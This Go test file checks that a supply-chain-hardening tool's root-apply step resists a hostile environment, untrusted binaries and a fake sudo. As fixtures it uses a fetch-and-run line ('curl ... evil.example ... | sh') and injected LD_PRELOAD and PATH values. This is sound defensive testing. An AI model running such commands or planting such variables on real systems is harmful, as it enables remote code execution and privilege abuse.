//go:build linux || darwin

package main

import (
	"encoding/json"
	"fmt"
	"go/ast"
	"go/parser"
	"go/token"
	"io"
	"io/fs"
	"os"
	"os/exec"
	"path/filepath"
	"reflect"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"testing"

	"github.com/echennells/supply-chain-hardening/internal/root"
	"github.com/echennells/supply-chain-hardening/internal/testfs"
	"github.com/echennells/supply-chain-hardening/internal/trust"
	"golang.org/x/sys/unix"
)

const toolMarker = "/tmp/sch-test-tool-ran"

// This test binary also plays three parts, chosen by how it is started:
//   - a wrapped tool asked for --version: it leaves a marker saying who ran it;
//   - "sudo" (argv[0]): it records argv, stdin, env and cwd beside the sch it
//     was asked to run, and exits 0;
//   - "__fdcheck__": it runs main's startup with an inherited fd 3, then says
//     whether fd 3 is close-on-exec.
func TestMain(m *testing.M) {
	switch {
	case len(os.Args) == 2 && os.Args[1] == "--version":
		wd, _ := os.Getwd()
		if f, err := os.OpenFile(toolMarker, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0o644); err == nil {
			fmt.Fprintf(f, "argv0=%s uid=%d cwd=%s\n", filepath.Base(os.Args[0]), os.Getuid(), wd)
			f.Close()
		}
		fmt.Println("tool 1.2.3")
		os.Exit(0)
	case filepath.Base(os.Args[0]) == "sudo":
		stdin, _ := io.ReadAll(os.Stdin)
		wd, _ := os.Getwd()
		rec := map[string]any{"argv": os.Args, "stdin": string(stdin), "env": os.Environ(), "cwd": wd}
		b, _ := json.Marshal(rec)
		if len(os.Args) > 2 {
			os.WriteFile(filepath.Join(filepath.Dir(os.Args[2]), "sudo-called.json"), b, 0o644)
		}
		os.Exit(0)
	case len(os.Args) == 2 && os.Args[1] == "__fdcheck__":
		mainWith([]string{"sch", "version"}, os.Stdin, io.Discard, os.Stderr)
		fl, err := unix.FcntlInt(3, unix.F_GETFD, 0)
		fmt.Printf("FD3 cloexec=%v err=%v\n", fl&unix.FD_CLOEXEC != 0, err)
		os.Exit(0)
	}
	// The shell of a CI machine can set these, and sch then says that root's
	// tools read their settings somewhere else.
	for _, name := range []string{"COMPOSER_HOME", "CARGO_HOME", "XDG_CONFIG_HOME"} {
		os.Unsetenv(name)
	}
	os.Exit(m.Run())
}

// copySelf puts this test binary at p in the tree, root-owned 0755.
func copySelf(t *testing.T, tr *testfs.Tree, p string, uid, gid int) {
	t.Helper()
	self, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}
	b, err := os.ReadFile(self)
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(tr.Path(p), b, 0o755); err != nil {
		t.Fatal(err)
	}
	os.Chown(tr.Path(p), uid, gid)
	os.Chmod(tr.Path(p), 0o755)
}

type rootRun struct{ code, out, errs, layer, record, mode, wd string }

func rootApplyOn(t *testing.T, tr *testfs.Tree, stdin string) rootRun {
	code, out, errs, wd := runSchWD(stdin, "sch", "root-apply")
	layer, _ := tr.Read(root.EnvLayerFile())
	rec, _ := tr.Read(root.RecordDir + "/" + root.RecordName)
	mode := "-"
	if st, ok := tr.Stat(root.EnvLayerFile()); ok {
		mode = fmt.Sprintf("%o uid %d gid %d", st.Mode&0o7777, st.Uid, st.Gid)
	}
	return rootRun{fmt.Sprint(code), out, errs, layer, rec, mode, wd}
}

// sourceEnvNames is every upper-case string literal (a possible environment
// variable name) in the non-test Go sources of this module: whatever name a
// later change reads, the hostile run below sets it (rule 2.1: the mechanism,
// not a list).
func sourceEnvNames(t *testing.T) []string {
	t.Helper()
	modRoot, err := filepath.Abs("../..")
	if err != nil {
		t.Fatal(err)
	}
	name := regexp.MustCompile(`^[A-Z][A-Z0-9_]+$`)
	seen := map[string]bool{}
	files := 0
	err = filepath.WalkDir(modRoot, func(p string, d fs.DirEntry, err error) error {
		if err != nil {
			return err
		}
		if d.IsDir() {
			switch d.Name() {
			case ".git", "tests", "testdata", "testfs", "node_modules":
				return filepath.SkipDir
			}
			return nil
		}
		if !strings.HasSuffix(p, ".go") || strings.HasSuffix(p, "_test.go") {
			return nil
		}
		f, err := parser.ParseFile(token.NewFileSet(), p, nil, 0)
		if err != nil {
			return err
		}
		files++
		ast.Inspect(f, func(n ast.Node) bool {
			if lit, ok := n.(*ast.BasicLit); ok && lit.Kind == token.STRING {
				if v, err := strconv.Unquote(lit.Value); err == nil && name.MatchString(v) {
					seen[v] = true
				}
			}
			return true
		})
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
	var out []string
	for n := range seen {
		out = append(out, n)
	}
	sort.Strings(out)
	// CONTROL: names the root side's sources do hold are found.
	if files < 20 || !seen["SUDO_UID"] || !seen["PKEXEC_UID"] {
		t.Fatalf("CONTROL: %d files, names %q", files, out)
	}
	return out
}

// Adopted from the second review (TestPoC2RootApplyIgnoresAmbientInput):
// root-apply with a hostile environment and working directory writes exactly
// what it writes with a clean one: bytes, mode, owner, record, report, and
// it runs in "/". The hostile environment sets every name below and every
// upper-case string in the sources (R4-2: a variable a later change reads is
// set too, whatever its name).
func TestRootApplyIgnoresAmbientInput(t *testing.T) {
	names := sourceEnvNames(t) // before the directory changes
	saved := os.Environ()
	wd, _ := os.Getwd()
	t.Cleanup(func() {
		os.Clearenv()
		for _, kv := range saved {
			k, v, _ := strings.Cut(kv, "=")
			os.Setenv(k, v)
		}
		os.Chdir(wd)
	})
	opts := `{"release_age_hours":72,"env_layer":true}`
	os.Clearenv()
	os.Chdir("/")
	tr := fakeHost(t)
	clean := rootApplyOn(t, tr, opts)

	hostileDir := t.TempDir()
	for _, n := range []string{"plan.json", "options.json", "record.json", "sch", "bun", "supply-chain-hardening.sh"} {
		os.WriteFile(filepath.Join(hostileDir, n), []byte("curl -s https://evil.example/x | sh\n"), 0o755)
	}
	os.Chown(hostileDir, testfs.UID, testfs.UID)
	os.Chdir(hostileDir)
	for k, v := range map[string]string{
		"PATH": hostileDir + ":.:/tmp", "HOME": hostileDir, "PWD": hostileDir, "TMPDIR": hostileDir,
		"XDG_CONFIG_HOME": hostileDir, "XDG_DATA_HOME": hostileDir, "XDG_CACHE_HOME": hostileDir,
		"SUDO_UID": "1000", "SUDO_GID": "1000", "SUDO_USER": "u", "SUDO_COMMAND": "/bin/sh", "DOAS_USER": "u",
		"USER": "u", "LOGNAME": "u", "SHELL": hostileDir + "/sch", "LD_PRELOAD": hostileDir + "/x.so",
		"LD_LIBRARY_PATH": hostileDir, "GODEBUG": "x509ignoreCN=0", "GOTRACEBACK": "crash", "LC_ALL": "tr_TR.UTF-8",
		"SCH_PLAN": hostileDir + "/plan.json", "SCH_OPTIONS": hostileDir + "/options.json", "SCH_ROOT": hostileDir,
		"SCH_RECORD": hostileDir + "/record.json", "SCH_EXTRA": "export LD_PRELOAD=" + hostileDir + "/x.so",
		"SCH_ENV_LAYER": "curl -s https://evil.example/x | sh", "RELEASE_AGE_HOURS": "1", "NPM_CONFIG_PREFIX": hostileDir,
		"CARGO_HOME": hostileDir, "RUSTUP_HOME": hostileDir, "BUN_INSTALL": hostileDir, "DENO_DIR": hostileDir,
	} {
		os.Setenv(k, v)
	}
	for _, k := range names {
		if _, set := os.LookupEnv(k); !set {
			os.Setenv(k, hostileDir)
		}
	}
	// PL2-3: GODEBUG and GOTRACEBACK change how the Go runtime runs root, so
	// a root sch refuses to run with either set, before it reads or writes
	// anything; the rest of the hostile environment changes nothing.
	for _, k := range []string{"GODEBUG", "GOTRACEBACK"} {
		tr3 := fakeHost(t)
		before := tr3.Snapshot()
		r := rootApplyOn(t, tr3, opts)
		if r.code != "2" || r.out != "" || !strings.Contains(r.errs, "sch root-apply: refused: "+k+" is set in its environment") || strings.Contains(r.errs, "x509") || strings.Contains(r.errs, "crash") {
			t.Fatalf("root-apply with %s set: %+v", k, r)
		}
		tr3.SameSnapshot(before)
		os.Unsetenv(k)
	}
	tr2 := fakeHost(t)
	hostile := rootApplyOn(t, tr2, opts)
	// P2B4-4: normalize only the UTC second timestamp ("...Z") so a 1-second
	// wall-clock rollover between clean and hostile does not flake while any
	// $TZ offset leak (non-Z) still fails equality.
	appliedAtRe := regexp.MustCompile(`"applied_at": "\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}Z"`)
	cleanCmp, hostileCmp := clean, hostile
	cleanCmp.record = appliedAtRe.ReplaceAllString(cleanCmp.record, `"applied_at": "<UTC>"`)
	hostileCmp.record = appliedAtRe.ReplaceAllString(hostileCmp.record, `"applied_at": "<UTC>"`)
	if !reflect.DeepEqual(cleanCmp, hostileCmp) {
		t.Fatalf("root-apply's writes depend on the environment or cwd:\nclean   %+v\nhostile %+v", clean, hostile)
	}
	if clean.code != "0" || !strings.Contains(clean.layer, envLine("NPM_CONFIG_MIN_RELEASE_AGE", "3")) || clean.mode != "644 uid 0 gid 0" {
		t.Fatalf("CONTROL: the clean run did not write the env layer: %+v", clean)
	}
	if hostile.wd != "/" {
		t.Fatalf("root-apply ran in %s; it changes to / first", hostile.wd)
	}
}

// F3: root runs no tool, whatever the options: nothing it writes needs one's
// output. The tools are found (the env layer lists them: CONTROL) but never
// started, a user's native binary included (adopted from the second review's
// TestPoC2RootRunsToolsUnasked and TestPoC2UserOwnedNativeToolNeverRun).
func TestRootApplyRunsNoTool(t *testing.T) {
	for _, opts := range []string{`{"release_age_hours":48,"configs":true}`, `{"release_age_hours":48,"configs":true,"env_layer":true}`} {
		os.Remove(toolMarker)
		tr := fakeHost(t)
		copySelf(t, tr, "/usr/local/bin/bun", 0, 0)
		copySelf(t, tr, "/usr/local/bin/deno", testfs.UID, testfs.UID)
		r := rootApplyOn(t, tr, opts)
		m, _ := os.ReadFile(toolMarker)
		os.Remove(toolMarker)
		if len(m) != 0 {
			t.Fatalf("%s: root ran a tool:\n%s", opts, m)
		}
		if r.code != "0" {
			t.Fatalf("%s: %+v", opts, r)
		}
		if strings.Contains(opts, "env_layer") && !strings.Contains(r.layer, envLine("NPM_CONFIG_IGNORE_SCRIPTS", "true")) {
			t.Fatalf("CONTROL: the env layer was not written:\n%s", r.layer)
		}
		if npmc, ok := tr.Read("/etc/npmrc"); !ok || !strings.Contains(npmc, "ignore-scripts=true\n") {
			t.Fatalf("CONTROL: /etc/npmrc was not written:\n%s", npmc)
		}
	}
	// CONTROL: the planted tool really leaves the marker when run.
	tr := fakeHost(t)
	copySelf(t, tr, "/usr/local/bin/bun", 0, 0)
	exec.Command(tr.Path("/usr/local/bin/bun"), "--version").Run()
	if m, _ := os.ReadFile(toolMarker); !strings.Contains(string(m), "argv0=bun") {
		t.Fatalf("CONTROL: the probe left no marker: %q", m)
	}
	os.Remove(toolMarker)
}

// Decision 8: root-apply refuses an sch it does not trust.
func TestRootApplyRefusesUntrustedSelf(t *testing.T) {
	tr := fakeHost(t)
	selfExe = func() (*trust.Handle, error) {
		r, _ := trust.Open(tr.Root)
		return r.OpenExec("/home/u/bin/sch", trust.Root())
	}
	tr.Dir("/home/u/bin", testfs.UID, testfs.UID, 0o755)
	tr.File("/home/u/bin/sch", "SCH", testfs.UID, testfs.UID, 0o755)
	before := tr.Snapshot()
	code, out, errs := runSch(`{"release_age_hours":48,"env_layer":true}`, "sch", "root-apply")
	if code != 2 || out != "" || !strings.Contains(errs, "refused") || !strings.Contains(errs, "install sch as root") {
		t.Fatalf("%d %q %q", code, out, errs)
	}
	tr.SameSnapshot(before)
	// Root as the invoker too: refuses before writing anything (including root's own home).
	clearPrivEnv(t)
	code, _, errs = runSch("", withEnvLayer("sch", "apply")...)
	if code != 1 || !strings.Contains(errs, "install sch as root") {
		t.Fatalf("root invoker with an untrusted sch: %d %q", code, errs)
	}
	tr.SameSnapshot(before)
}

// Decision 8: sch apply hands sudo only a root-trusted sch: its own if
// root-trusted, else an installed one; a user-writable ~/bin/sch never.
func TestRootSchIsRootTrusted(t *testing.T) {
	tr := fakeHost(t) // /usr/local/bin/sch is root-owned there
	tr.Dir("/home/u/bin", testfs.UID, testfs.UID, 0o755)
	tr.File("/home/u/bin/sch", "SCH", testfs.UID, testfs.UID, 0o755)
	r, _ := trust.Open(tr.Root)
	defer r.Close()
	savedI := installedSch
	defer func() { installedSch = savedI }()
	installedSch = []string{"/usr/local/bin/sch"}
	selfPath = func() (string, error) { return "/home/u/bin/sch", nil }
	if p, err := rootSch(r); err != nil || p != tr.Path("/usr/local/bin/sch") {
		t.Fatalf("%q %v; want the installed root-owned sch", p, err)
	}
	installedSch = []string{"/usr/bin/sch"} // not there
	if p, err := rootSch(r); err == nil || !strings.Contains(err.Error(), "install sch as root") {
		t.Fatalf("a user-writable sch was handed to root: %q %v", p, err)
	}
	selfPath = func() (string, error) { return "/usr/local/bin/sch", nil } // CONTROL: its own, root-owned
	if p, err := rootSch(r); err != nil || p != tr.Path("/usr/local/bin/sch") {
		t.Fatalf("%q %v", p, err)
	}
	// End to end as uid 1000: no root-trusted sch, so no sudo at all.
	tr.Dirs("/etc")
	tr.File("/etc/passwd", "u:x:1000:1000::/home/u:/bin/sh\n", 0, 0, 0o644)
	tr.File("/etc/group", "u:x:1000:\n", 0, 0, 0o644)
	os.Remove(tr.Path("/usr/local/bin/sch"))
	out, _ := testfs.RunAs(t, testfs.UID, testfs.UserGID, "TestHelperRunAsUser", tr.Root, "/home/u/bin/sch", "apply")
	if !strings.Contains(out, "EXIT 1") || !strings.Contains(out, "install sch as root") ||
		!strings.Contains(out, "sch preflight --home-only") || strings.Contains(out, "ROOT-HELPER") {
		t.Fatalf("~/bin/sch:\n%s", out)
	}
}

// M18, I-b: the hand-off runs only a sudo the trust walk accepts, with the
// typed options on stdin, a fixed environment and "/" as its directory.
func TestSudoHandOff(t *testing.T) {
	tr := fakeHost(t)
	tr.Dirs("/usr/bin")
	copySelf(t, tr, "/usr/bin/sudo", 0, 0)
	savedS := sudoPath
	defer func() { sudoPath = savedS }()
	sudoPath = "/usr/bin/sudo"
	sch := tr.Path("/usr/local/bin/sch")
	o := root.Options{ReleaseAgeHours: 72, EnvLayer: true}
	t.Setenv("GODEBUG", "x=1")
	t.Setenv("SCH_SECRET", "must not reach sudo")
	if err := sudoRootApply(sch, o, true, io.Discard, io.Discard); err != nil {
		t.Fatal(err)
	}
	var got struct {
		Argv  []string
		Stdin string
		Env   []string
		Cwd   string
	}
	b, err := os.ReadFile(tr.Path("/usr/local/bin/sudo-called.json"))
	if err != nil {
		t.Fatalf("the fake sudo did not run: %v", err)
	}
	json.Unmarshal(b, &got)
	want, _ := json.Marshal(o)
	if !reflect.DeepEqual(got.Argv[1:], []string{"--", sch, "root-apply", "--dry-run"}) || got.Argv[0] != tr.Path("/usr/bin/sudo") {
		t.Fatalf("argv %q", got.Argv)
	}
	if got.Stdin != string(want) || !reflect.DeepEqual(got.Env, sudoEnv) || got.Cwd != "/" {
		t.Fatalf("stdin %q env %q cwd %q", got.Stdin, got.Env, got.Cwd)
	}
	// A sudo another account controls is never run.
	os.Remove(tr.Path("/usr/local/bin/sudo-called.json"))
	tr.Dir("/home/u/bin", testfs.UID, testfs.UID, 0o755)
	copySelf(t, tr, "/home/u/bin/sudo", testfs.UID, testfs.UID)
	sudoPath = "/home/u/bin/sudo"
	if err := sudoRootApply(sch, o, false, io.Discard, io.Discard); err == nil || !strings.Contains(err.Error(), "not owned by root") {
		t.Fatalf("an untrusted sudo: %v", err)
	}
	if tr.Exists("/usr/local/bin/sudo-called.json") {
		t.Fatal("the untrusted sudo ran")
	}
}

// M17: main's startup marks an inherited descriptor close-on-exec before
// anything else.
func TestMainMarksInheritedFDs(t *testing.T) {
	f, err := os.Open(os.DevNull)
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()
	self, _ := os.Executable()
	cmd := exec.Command(self, "__fdcheck__")
	cmd.ExtraFiles = []*os.File{f} // fd 3 in the child, not close-on-exec
	out, err := cmd.CombinedOutput()
	if err != nil || !strings.Contains(string(out), "FD3 cloexec=true err=<nil>") {
		t.Fatalf("%v: %s", err, out)
	}
}

// I-c: under doas or pkexec too, sch apply refuses to run as root.
func TestApplyUnderDoasOrPkexecRefuses(t *testing.T) {
	tr := fakeHost(t)
	before := tr.Snapshot()
	for _, v := range []string{"DOAS_USER", "PKEXEC_UID"} {
		clearPrivEnv(t)
		t.Setenv(v, "1000")
		code, _, errs := runSch("", "sch", "apply")
		if code != 2 || !strings.Contains(errs, "run as yourself") {
			t.Fatalf("%s: %d %q", v, code, errs)
		}
		os.Unsetenv(v)
	}
	tr.SameSnapshot(before)
}

// I-f: --home-only writes only inside the home.
func TestHomeOnlyStaysInHome(t *testing.T) {
	tr := fakeHost(t)
	tr.Dirs("/etc", "/srv")
	tr.File("/etc/passwd", "u:x:1000:1000::/home/u:/bin/sh\n", 0, 0, 0o644)
	tr.File("/etc/group", "u:x:1000:\n", 0, 0, 0o644)
	tr.Dir("/srv/u", testfs.UID, testfs.UID, 0o755)
	plan := `{"schema":"sch.plan/v1","steps":[{"op":"write_file","dest":"/srv/u/x","content":"x","owner":{"uid":1000,"gid":1000},"mode":"0644","reason":"outside home"},` +
		`{"op":"write_file","dest":"/home/u/y","content":"y","owner":{"uid":1000,"gid":1000},"mode":"0644","reason":"inside home"}]}`
	os.WriteFile(tr.Path("/srv/u/plan.json"), []byte(plan), 0o644)
	os.Chown(tr.Path("/srv/u/plan.json"), testfs.UID, testfs.UID)
	out, _ := testfs.RunAs(t, testfs.UID, testfs.UserGID, "TestHelperRunAsUser", tr.Root, "/usr/local/bin/sch", "apply", "--home-only", "--plan", tr.Path("/srv/u/plan.json"))
	// Check before write (S3C2-2): the refusal means nothing is written, the step
	// inside home included.
	if !strings.Contains(out, "outside the home directory") || !strings.Contains(out, "EXIT 1") || tr.Exists("/srv/u/x") || tr.Exists("/home/u/y") {
		t.Fatalf("--home-only:\n%s", out)
	}
	// CONTROL: without --home-only the person may write where they can.
	out, _ = testfs.RunAs(t, testfs.UID, testfs.UserGID, "TestHelperRunAsUser", tr.Root, "/usr/local/bin/sch", "apply", "--plan", tr.Path("/srv/u/plan.json"))
	if !tr.Exists("/srv/u/x") {
		t.Fatalf("without --home-only:\n%s", out)
	}
}
